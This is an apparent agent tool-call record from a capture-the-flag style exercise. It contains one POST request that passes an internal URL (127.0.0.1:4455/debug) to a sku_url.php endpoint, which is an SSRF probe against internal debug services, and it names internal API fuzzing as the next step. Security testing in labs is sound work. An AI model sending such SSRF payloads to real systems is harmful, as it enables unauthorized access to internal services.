# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag、调试信息或异常错误","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/debug","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_internal_api_debug_endpoints","next_movements":[{"id":"internal_api_json_array_fuzz","op":"doing"}]}
```

